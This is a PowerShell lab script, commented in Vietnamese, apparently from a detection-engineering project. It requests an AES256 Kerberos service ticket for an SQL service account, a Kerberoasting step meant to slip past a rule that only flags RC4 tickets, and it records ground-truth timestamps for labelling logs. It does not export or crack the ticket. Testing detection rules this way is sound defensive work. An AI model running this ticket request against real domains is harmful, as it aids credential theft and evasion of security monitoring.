<#
.SYNOPSIS
    evasion_aes256_opsec_0x12.ps1
    Kich ban 2B (evasion): Kerberoasting OpSec xin ve AES256 (0x12) nham vao SVC_HIS_Database.
    Vi V1 chi loc TicketEncryptionType = 0x17 nen ve 0x12 vuot qua V1. Lam duoc bang .NET
    native, khong can tool ngoai.
.NOTES
    Lab co lap. MITRE: T1558.003.
    Ky thuat: xin ve TGS cho SPN bang .NET native; KDC cap AES256 (0x12) mac dinh ->
    ne duoc V1 (chi bat 0x17) ma khong can cong cu ngoai. Diem yeu nam o luat phu thuoc encryption-type,
    V3/V4 moi la huong phat hien dung. Chi tiet: xem docs/PROVENANCE_detection_rules.md.
#>

param(
    [string]$Spn = "MSSQLSvc/SRV02.clinic.local:1433"
)

$ErrorActionPreference = "SilentlyContinue"

# Ghi moc ground truth ra CSV de gan nhan .evtx 
$GtFile = "C:\ground_truth.csv"
if (-not (Test-Path $GtFile)) { "timestamp,scenario,phase" | Set-Content -Path $GtFile -Encoding UTF8 }
$start = Get-Date   # chi ghi vao file khi da xin duoc ve

Write-Host "[*] [SC2-2B EVASION] Kerberoast OpSec xin ve AES256 0x12 nham $Spn (muc tieu: vuot qua V1)." -ForegroundColor Cyan
Write-Host "    bat dau: $(Get-Date -Format 'o')" -ForegroundColor Yellow

Add-Type -AssemblyName System.IdentityModel
klist purge | Out-Null    # con ve cu trong cache thi khong co TGS-REQ moi -> khong co 4769
try {
    # Xin ve TGS cho SPN. KDC cap AES256 (0x12) vi tai khoan ho tro AES.
    $token = New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $Spn
    Write-Host "    Da xin duoc ve TGS cho $Spn (du kien 0x12 AES256). Token Id: $($token.Id)" -ForegroundColor Gray
}
catch {
    throw "Khong xin duoc ve, khong ghi ground truth. Kiem tra SPN $Spn da gan dung tai khoan chua (guide muc 5). Loi: $($_.Exception.Message)"
}
$end = Get-Date

# Pha 2B chi sinh 4769 de kiem thu luat; khong export ve crack pwd (do an la detection engineering)

"$($start.ToString('o')),SC2-2B,START" | Add-Content -Path $GtFile
"$($end.ToString('o')),SC2-2B,END"     | Add-Content -Path $GtFile

Write-Host "    ket thuc: $(Get-Date -Format 'o')" -ForegroundColor Yellow
Write-Host "[+] [SC2-2B] Xong. Kiem tra DC01 -> Security log -> Event ID 4769, TicketEncryptionType 0x12." -ForegroundColor Green
